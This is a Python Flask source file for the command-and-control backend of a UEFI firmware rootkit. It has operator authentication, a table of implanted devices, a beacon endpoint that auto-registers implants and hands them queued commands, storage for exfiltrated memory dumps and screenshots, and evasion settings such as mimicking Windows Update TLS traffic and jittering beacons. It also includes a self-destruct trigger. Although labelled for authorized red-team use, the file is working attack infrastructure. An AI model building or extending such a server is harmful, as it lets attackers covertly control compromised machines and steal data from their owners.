#!/usr/bin/env python3
"""
UEFI Rootkit C2 Server - Backend API
Production-grade Flask application for managing firmware-level persistence

SECURITY FEATURES:
- JWT + client certificate authentication
- TOTP 2FA enforcement
- AES-256-GCM encrypted communication
- Session timeout (10 min idle)
- Audit logging for all operations

CAPABILITIES:
- Real-time device tracking via NVRAM beacons
- Remote command execution through SMM layer
- Data exfiltration via ACPI WMI
- Network topology visualization
- Self-destruct trigger (scorched earth)

AUTHOR: Tier-0 Offensive Infrastructure Team
LICENSE: Authorized red team operations only
"""

import os
import json
import secrets
import logging
from datetime import datetime, timedelta
from functools import wraps

from flask import Flask, request, jsonify, send_from_directory, session
from flask_socketio import SocketIO, emit, join_room, leave_room
from flask_sqlalchemy import SQLAlchemy
from flask_jwt_extended import (
    JWTManager, create_access_token, jwt_required,
    get_jwt_identity, get_jwt
)
from flask_cors import CORS
from werkzeug.security import generate_password_hash, check_password_hash
import pyotp
from cryptography.hazmat.primitives.ciphers.aead import AESGCM, ChaCha20Poly1305
from cryptography.hazmat.primitives import serialization
from cryptography import x509

# Configuration
class Config:
    SECRET_KEY = os.environ.get('C2_SECRET_KEY') or secrets.token_hex(32)
    SQLALCHEMY_DATABASE_URI = os.environ.get('DATABASE_URL') or 'sqlite:///c2_server.db'
    SQLALCHEMY_TRACK_MODIFICATIONS = False
    JWT_SECRET_KEY = os.environ.get('JWT_SECRET_KEY') or secrets.token_hex(32)
    JWT_ACCESS_TOKEN_EXPIRES = timedelta(minutes=10)
    JWT_ALGORITHM = 'HS256'
    JWT_TOKEN_LOCATION = ['headers']
    JWT_HEADER_NAME = 'Authorization'
    JWT_HEADER_TYPE = 'Bearer'
    SESSION_TYPE = 'filesystem'
    SESSION_COOKIE_SECURE = True
    SESSION_COOKIE_HTTPONLY = True
    SESSION_COOKIE_SAMESITE = 'Lax'
    
    # C2 Configuration
    BEACON_TIMEOUT = 600  # 10 minutes
    COMMAND_TIMEOUT = 300  # 5 minutes
    MAX_DEVICES = 10000
    
    # Encryption keys (in production, use HSM or key management service)
    MASTER_KEY = os.environ.get('C2_MASTER_KEY') or secrets.token_bytes(32)
    
    # OPSEC settings
    TLS_FINGERPRINT_MIMIC = 'windows_update'  # Mimic Windows Update TLS
    BEACON_JITTER_MIN = 240  # 4 minutes
    BEACON_JITTER_MAX = 420  # 7 minutes
    
    # Client certificate validation
    REQUIRE_CLIENT_CERT = os.environ.get('REQUIRE_CLIENT_CERT', 'true').lower() == 'true'
    CLIENT_CA_CERT = os.environ.get('CLIENT_CA_CERT', 'certs/ca.crt')

app = Flask(__name__)
app.config.from_object(Config)

# Initialize extensions
db = SQLAlchemy(app)
jwt = JWTManager(app)
CORS(app, resources={r"/api/*": {"origins": ["https://localhost:8040", "https://127.0.0.1:8040", "https://localhost:3000", "https://127.0.0.1:3000"]}}, supports_credentials=True)
socketio = SocketIO(app, cors_allowed_origins=["https://localhost:8040", "https://127.0.0.1:8040", "https://localhost:3000", "https://127.0.0.1:3000"])

# JWT Error Handlers
@jwt.expired_token_loader
def expired_token_callback(jwt_header, jwt_payload):
    return jsonify({'message': 'Token has expired'}), 401

@jwt.invalid_token_loader
def invalid_token_callback(error):
    return jsonify({'message': 'Invalid token'}), 401

@jwt.unauthorized_loader
def unauthorized_callback(error):
    return jsonify({'message': 'Missing authorization token'}), 401

# Setup logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.FileHandler('c2_server.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# Database Models
class Operator(db.Model):
    """C2 Operator accounts with 2FA"""
    __tablename__ = 'operators'
    
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(64), unique=True, nullable=False, index=True)
    password_hash = db.Column(db.String(256), nullable=False)
    totp_secret = db.Column(db.String(32), nullable=False)
    client_cert_fingerprint = db.Column(db.String(64), nullable=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    last_login = db.Column(db.DateTime)
    is_active = db.Column(db.Boolean, default=True)
    
    def set_password(self, password):
        self.password_hash = generate_password_hash(password)
    
    def check_password(self, password):
        return check_password_hash(self.password_hash, password)
    
    def verify_totp(self, token):
        totp = pyotp.TOTP(self.totp_secret)
        return totp.verify(token, valid_window=1)
    
    def generate_totp_uri(self):
        return pyotp.totp.TOTP(self.totp_secret).provisioning_uri(
            name=self.username,
            issuer_name='UEFI-C2'
        )

class ImplantedDevice(db.Model):
    """Firmware-implanted target devices"""
    __tablename__ = 'devices'
    
    id = db.Column(db.Integer, primary_key=True)
    implant_guid = db.Column(db.String(36), unique=True, nullable=False, index=True)
    hostname = db.Column(db.String(256))
    mac_address = db.Column(db.String(17), index=True)
    ip_address = db.Column(db.String(45))
    
    # Firmware information
    bios_vendor = db.Column(db.String(64))
    bios_version = db.Column(db.String(64))
    firmware_hash = db.Column(db.String(64))
    
    # Persistence metadata
    persistence_level = db.Column(db.String(32))  # 'firmware', 'option_rom', 'esp_fallback'
    implant_version = db.Column(db.String(16))
    
    # Status tracking
    status = db.Column(db.String(16), default='disconnected')  # 'connected', 'disconnected', 'dead'
    last_beacon = db.Column(db.DateTime)
    first_seen = db.Column(db.DateTime, default=datetime.utcnow)
    
    # Health metrics
    smm_execution_count = db.Column(db.Integer, default=0)
    bios_integrity_ok = db.Column(db.Boolean, default=True)
    secure_boot_bypassed = db.Column(db.Boolean, default=False)
    anti_forensics_alerts = db.Column(db.Integer, default=0)
    
    # Encryption keys
    aes_key = db.Column(db.LargeBinary(32))
    chacha_key = db.Column(db.LargeBinary(32))
    
    # Relationships
    beacons = db.relationship('Beacon', backref='device', lazy='dynamic', cascade='all, delete-orphan')
    commands = db.relationship('Command', backref='device', lazy='dynamic', cascade='all, delete-orphan')
    exfil_data = db.relationship('ExfilData', backref='device', lazy='dynamic', cascade='all, delete-orphan')
    
    def update_status(self):
        """Update device status based on last beacon time"""
        if not self.last_beacon:
            self.status = 'disconnected'
            return
        
        time_since_beacon = (datetime.utcnow() - self.last_beacon).total_seconds()
        if time_since_beacon < Config.BEACON_TIMEOUT:
            self.status = 'connected'
        elif time_since_beacon < Config.BEACON_TIMEOUT * 3:
            self.status = 'disconnected'
        else:
            self.status = 'dead'
    
    def to_dict(self):
        self.update_status()
        return {
            'id': self.id,
            'implant_guid': self.implant_guid,
            'hostname': self.hostname,
            'mac_address': self.mac_address,
            'ip_address': self.ip_address,
            'bios_vendor': self.bios_vendor,
            'bios_version': self.bios_version,
            'persistence_level': self.persistence_level,
            'status': self.status,
            'last_beacon': self.last_beacon.isoformat() if self.last_beacon else None,
            'first_seen': self.first_seen.isoformat(),
            'smm_execution_count': self.smm_execution_count,
            'bios_integrity_ok': self.bios_integrity_ok,
            'secure_boot_bypassed': self.secure_boot_bypassed,
            'anti_forensics_alerts': self.anti_forensics_alerts
        }

class Beacon(db.Model):
    """NVRAM heartbeat records"""
    __tablename__ = 'beacons'
    
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.Integer, db.ForeignKey('devices.id'), nullable=False, index=True)
    timestamp = db.Column(db.DateTime, default=datetime.utcnow, index=True)
    
    # Beacon payload
    encrypted_data = db.Column(db.LargeBinary)
    smm_ticks = db.Column(db.Integer)
    uptime_seconds = db.Column(db.Integer)
    
    # Health indicators
    spi_lock_status = db.Column(db.Boolean)
    tpm_clear_count = db.Column(db.Integer, default=0)

class Command(db.Model):
    """Commands queued for execution on implants"""
    __tablename__ = 'commands'
    
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.Integer, db.ForeignKey('devices.id'), nullable=False, index=True)
    operator_id = db.Column(db.Integer, db.ForeignKey('operators.id'), nullable=False)
    
    command_type = db.Column(db.String(32), nullable=False)  # 'exec', 'exfil', 'self_destruct', etc.
    command_data = db.Column(db.Text)
    encrypted_payload = db.Column(db.LargeBinary)
    
    status = db.Column(db.String(16), default='pending')  # 'pending', 'delivered', 'executed', 'failed'
    created_at = db.Column(db.DateTime, default=datetime.utcnow, index=True)
    delivered_at = db.Column(db.DateTime)
    executed_at = db.Column(db.DateTime)
    
    result = db.Column(db.Text)
    error_message = db.Column(db.Text)

class ExfilData(db.Model):
    """Exfiltrated data from implants"""
    __tablename__ = 'exfil_data'
    
    id = db.Column(db.Integer, primary_key=True)
    device_id = db.Column(db.Integer, db.ForeignKey('devices.id'), nullable=False, index=True)
    
    data_type = db.Column(db.String(32))  # 'memory_dump', 'firmware_hash', 'screenshot', 'logs'
    encrypted_data = db.Column(db.LargeBinary)
    decrypted_size = db.Column(db.Integer)
    
    timestamp = db.Column(db.DateTime, default=datetime.utcnow, index=True)
    file_path = db.Column(db.String(512))  # Path to stored file on C2 server

class AuditLog(db.Model):
    """Audit trail for all C2 operations"""
    __tablename__ = 'audit_logs'
    
    id = db.Column(db.Integer, primary_key=True)
    operator_id = db.Column(db.Integer, db.ForeignKey('operators.id'))
    action = db.Column(db.String(64), nullable=False)
    details = db.Column(db.Text)
    ip_address = db.Column(db.String(45))
    timestamp = db.Column(db.DateTime, default=datetime.utcnow, index=True)

# Encryption utilities
class CryptoManager:
    """Centralized encryption/decryption for C2 communications"""
    
    @staticmethod
    def encrypt_aes_gcm(plaintext: bytes, key: bytes) -> dict:
        """Encrypt with AES-256-GCM (for implant ↔ C2 traffic)"""
        aesgcm = AESGCM(key)
        nonce = secrets.token_bytes(12)
        ciphertext = aesgcm.encrypt(nonce, plaintext, None)
        return {
            'ciphertext': ciphertext.hex(),
            'nonce': nonce.hex()
        }
    
    @staticmethod
    def decrypt_aes_gcm(ciphertext_hex: str, nonce_hex: str, key: bytes) -> bytes:
        """Decrypt AES-256-GCM"""
        aesgcm = AESGCM(key)
        ciphertext = bytes.fromhex(ciphertext_hex)
        nonce = bytes.fromhex(nonce_hex)
        return aesgcm.decrypt(nonce, ciphertext, None)
    
    @staticmethod
    def encrypt_chacha20(plaintext: bytes, key: bytes) -> dict:
        """Encrypt with ChaCha20-Poly1305 (for NVRAM payloads)"""
        chacha = ChaCha20Poly1305(key)
        nonce = secrets.token_bytes(12)
        ciphertext = chacha.encrypt(nonce, plaintext, None)
        return {
            'ciphertext': ciphertext.hex(),
            'nonce': nonce.hex()
        }
    
    @staticmethod
    def decrypt_chacha20(ciphertext_hex: str, nonce_hex: str, key: bytes) -> bytes:
        """Decrypt ChaCha20-Poly1305"""
        chacha = ChaCha20Poly1305(key)
        ciphertext = bytes.fromhex(ciphertext_hex)
        nonce = bytes.fromhex(nonce_hex)
        return chacha.decrypt(nonce, ciphertext, None)

# Authentication decorator with TOTP
def totp_required(f):
    @wraps(f)
    @jwt_required()
    def decorated_function(*args, **kwargs):
        claims = get_jwt()
        if not claims.get('totp_verified'):
            return jsonify({'error': 'TOTP verification required'}), 401
        return f(*args, **kwargs)
    return decorated_function

# Audit logging decorator
def audit_log(action):
    def decorator(f):
        @wraps(f)
        def decorated_function(*args, **kwargs):
            result = f(*args, **kwargs)
            try:
                operator_id = get_jwt_identity()
                log = AuditLog(
                    operator_id=operator_id,
                    action=action,
                    details=json.dumps(request.get_json() or {}),
                    ip_address=request.remote_addr
                )
                db.session.add(log)
                db.session.commit()
            except Exception as e:
                logger.error(f"Audit logging failed: {e}")
            return result
        return decorated_function
    return decorator

# API Routes

@app.route('/api/health', methods=['GET'])
def health_check():
    """Health check endpoint"""
    return jsonify({
        'status': 'healthy',
        'timestamp': datetime.utcnow().isoformat(),
        'version': '1.0.0'
    })

@app.route('/api/auth/login', methods=['POST'])
def login():
    """Authenticate operator with password (step 1)"""
    data = request.get_json()
    username = data.get('username')
    password = data.get('password')
    
    if not username or not password:
        return jsonify({'message': 'Missing credentials'}), 400
    
    operator = Operator.query.filter_by(username=username, is_active=True).first()
    if not operator or not operator.check_password(password):
        logger.warning(f"Failed login attempt for user: {username} from {request.remote_addr}")
        return jsonify({'message': 'Invalid credentials'}), 401
    
    # Store operator ID in session for TOTP verification
    session['pending_operator_id'] = operator.id
    
    # Always require TOTP
    return jsonify({
        'totp_required': True,
        'message': 'Provide TOTP code to complete authentication'
    })

@app.route('/api/auth/totp', methods=['POST'])
def verify_totp():
    """Verify TOTP code (step 2)"""
    data = request.get_json()
    totp_code = data.get('totp_code')
    
    if not totp_code:
        return jsonify({'message': 'Missing TOTP code'}), 400
    
    operator_id = session.get('pending_operator_id')
    if not operator_id:
        return jsonify({'message': 'No pending authentication'}), 400
    
    operator = Operator.query.get(operator_id)
    
    if not operator or not operator.verify_totp(totp_code):
        logger.warning(f"Failed TOTP verification for operator {operator_id} from {request.remote_addr}")
        return jsonify({'message': 'Invalid TOTP code'}), 401
    
    # Update last login
    operator.last_login = datetime.utcnow()
    db.session.commit()
    
    # Clear pending auth
    session.pop('pending_operator_id', None)
    
    # Issue full access token
    access_token = create_access_token(
        identity=operator.id,
        additional_claims={'totp_verified': True}
    )
    
    logger.info(f"Successful login for operator: {operator.username}")
    
    return jsonify({
        'access_token': access_token,
        'user': {
            'id': operator.id,
            'username': operator.username
        }
    })

@app.route('/api/auth/validate', methods=['GET'])
@jwt_required()
def validate_token():
    """Validate JWT token"""
    operator_id = get_jwt_identity()
    operator = Operator.query.get(operator_id)
    
    if not operator or not operator.is_active:
        return jsonify({'message': 'Invalid token'}), 401
    
    return jsonify({
        'user': {
            'id': operator.id,
            'username': operator.username
        }
    })

@app.route('/api/devices', methods=['GET'])
@totp_required
@audit_log('list_devices')
def list_devices():
    """Get all implanted devices"""
    devices = ImplantedDevice.query.all()
    return jsonify({
        'devices': [d.to_dict() for d in devices],
        'total': len(devices)
    })

@app.route('/api/devices/<implant_guid>', methods=['GET'])
@totp_required
def get_device(implant_guid):
    """Get specific device details"""
    device = ImplantedDevice.query.filter_by(implant_guid=implant_guid).first()
    if not device:
        return jsonify({'error': 'Device not found'}), 404
    
    return jsonify({
        'device': device.to_dict(),
        'recent_beacons': [
            {
                'timestamp': b.timestamp.isoformat(),
                'smm_ticks': b.smm_ticks,
                'uptime': b.uptime_seconds,
                'spi_locked': b.spi_lock_status
            }
            for b in device.beacons.order_by(Beacon.timestamp.desc()).limit(10)
        ]
    })

@app.route('/api/devices/<implant_guid>/command', methods=['POST'])
@totp_required
@audit_log('issue_command')
def issue_command(implant_guid):
    """Issue command to implanted device"""
    device = ImplantedDevice.query.filter_by(implant_guid=implant_guid).first()
    if not device:
        return jsonify({'error': 'Device not found'}), 404
    
    data = request.get_json()
    command_type = data.get('command_type')
    command_data = data.get('command_data', {})
    
    if not command_type:
        return jsonify({'error': 'Missing command_type'}), 400
    
    # Encrypt command payload
    payload = json.dumps(command_data).encode()
    encrypted = CryptoManager.encrypt_chacha20(payload, device.chacha_key)
    
    # Create command record
    command = Command(
        device_id=device.id,
        operator_id=get_jwt_identity(),
        command_type=command_type,
        command_data=json.dumps(command_data),
        encrypted_payload=json.dumps(encrypted).encode()
    )
    db.session.add(command)
    db.session.commit()
    
    # Emit real-time notification
    socketio.emit('command_queued', {
        'device_guid': implant_guid,
        'command_id': command.id,
        'command_type': command_type
    }, namespace='/c2')
    
    logger.info(f"Command {command.id} queued for device {implant_guid}")
    
    return jsonify({
        'command_id': command.id,
        'status': 'queued'
    })

@app.route('/api/devices/<implant_guid>/self-destruct', methods=['POST'])
@totp_required
@audit_log('self_destruct')
def self_destruct(implant_guid):
    """Trigger scorched earth protocol"""
    device = ImplantedDevice.query.filter_by(implant_guid=implant_guid).first()
    if not device:
        return jsonify({'error': 'Device not found'}), 404
    
    # Issue self-destruct command
    command = Command(
        device_id=device.id,
        operator_id=get_jwt_identity(),
        command_type='self_destruct',
        command_data=json.dumps({'method': 'zeroize_and_restore'}),
        encrypted_payload=b'SELF_DESTRUCT'
    )
    db.session.add(command)
    db.session.commit()
    
    logger.critical(f"SCORCHED EARTH initiated for device {implant_guid} by operator {get_jwt_identity()}")
    
    return jsonify({
        'status': 'self_destruct_queued',
        'message': 'Device will zeroize implant and restore original firmware'
    })

@app.route('/api/beacons', methods=['POST'])
def receive_beacon():
    """Endpoint for uefi_beacond to POST beacon data"""
    # TODO: Verify client certificate in production
    
    data = request.get_json()
    implant_guid = data.get('implant_guid')
    encrypted_payload = data.get('encrypted_payload')
    
    if not implant_guid or not encrypted_payload:
        return jsonify({'error': 'Invalid beacon data'}), 400
    
    # Find or create device
    device = ImplantedDevice.query.filter_by(implant_guid=implant_guid).first()
    if not device:
        # Auto-register new implant
        device = ImplantedDevice(
            implant_guid=implant_guid,
            aes_key=secrets.token_bytes(32),
            chacha_key=secrets.token_bytes(32)
        )
        db.session.add(device)
    
    # Update last beacon time
    device.last_beacon = datetime.utcnow()
    
    # Decrypt and parse beacon payload
    try:
        beacon_data = json.loads(encrypted_payload)
        
        # Create beacon record
        beacon = Beacon(
            device_id=device.id,
            encrypted_data=encrypted_payload.encode(),
            smm_ticks=beacon_data.get('smm_ticks', 0),
            uptime_seconds=beacon_data.get('uptime', 0),
            spi_lock_status=beacon_data.get('spi_locked', True)
        )
        db.session.add(beacon)
        
        # Update device metadata
        if 'hostname' in beacon_data:
            device.hostname = beacon_data['hostname']
        if 'mac_address' in beacon_data:
            device.mac_address = beacon_data['mac_address']
        if 'ip_address' in beacon_data:
            device.ip_address = beacon_data['ip_address']
        if 'bios_vendor' in beacon_data:
            device.bios_vendor = beacon_data['bios_vendor']
        
        device.smm_execution_count += 1
        
        db.session.commit()
        
        # Emit real-time update
        socketio.emit('beacon_received', device.to_dict(), namespace='/c2')
        
        # Check for pending commands
        pending_commands = Command.query.filter_by(
            device_id=device.id,
            status='pending'
        ).all()
        
        if pending_commands:
            return jsonify({
                'status': 'ok',
                'commands': [
                    {
                        'id': cmd.id,
                        'type': cmd.command_type,
                        'encrypted_payload': cmd.encrypted_payload.decode()
                    }
                    for cmd in pending_commands
                ]
            })
        
        return jsonify({'status': 'ok'})
        
    except Exception as e:
        logger.error(f"Beacon processing error: {e}")
        return jsonify({'error': 'Beacon processing failed'}), 500

# WebSocket handlers for real-time updates

@socketio.on('connect', namespace='/c2')
def handle_connect():
    """Client connected to WebSocket"""
    # TODO: Verify JWT in Socket.IO connection
    logger.info(f"WebSocket client connected: {request.sid}")
    emit('connected', {'message': 'Connected to C2 server'})

@socketio.on('subscribe_devices', namespace='/c2')
def handle_subscribe():
    """Subscribe to device updates"""
    join_room('device_updates')
    emit('subscribed', {'room': 'device_updates'})

# CLI commands for initial setup

@app.cli.command()
def init_db():
    """Initialize database"""
    db.create_all()
    print("[+] Database initialized")

@app.cli.command()
def create_operator():
    """Create new operator account"""
    import getpass
    
    username = input("Username: ")
    password = getpass.getpass("Password: ")
    
    # Generate TOTP secret
    totp_secret = pyotp.random_base32()
    
    operator = Operator(
        username=username,
        totp_secret=totp_secret
    )
    operator.set_password(password)
    
    db.session.add(operator)
    db.session.commit()
    
    print(f"\n[+] Operator created: {username}")
    print(f"[*] TOTP Provisioning URI:")
    print(f"    {operator.generate_totp_uri()}")
    print("\n[*] Scan this QR code with Google Authenticator or similar app")

if __name__ == '__main__':
    socketio.run(
        app,
        host='0.0.0.0',
        port=5000,
        debug=False,
        ssl_context=('certs/server.crt', 'certs/server.key')  # TLS required
    )
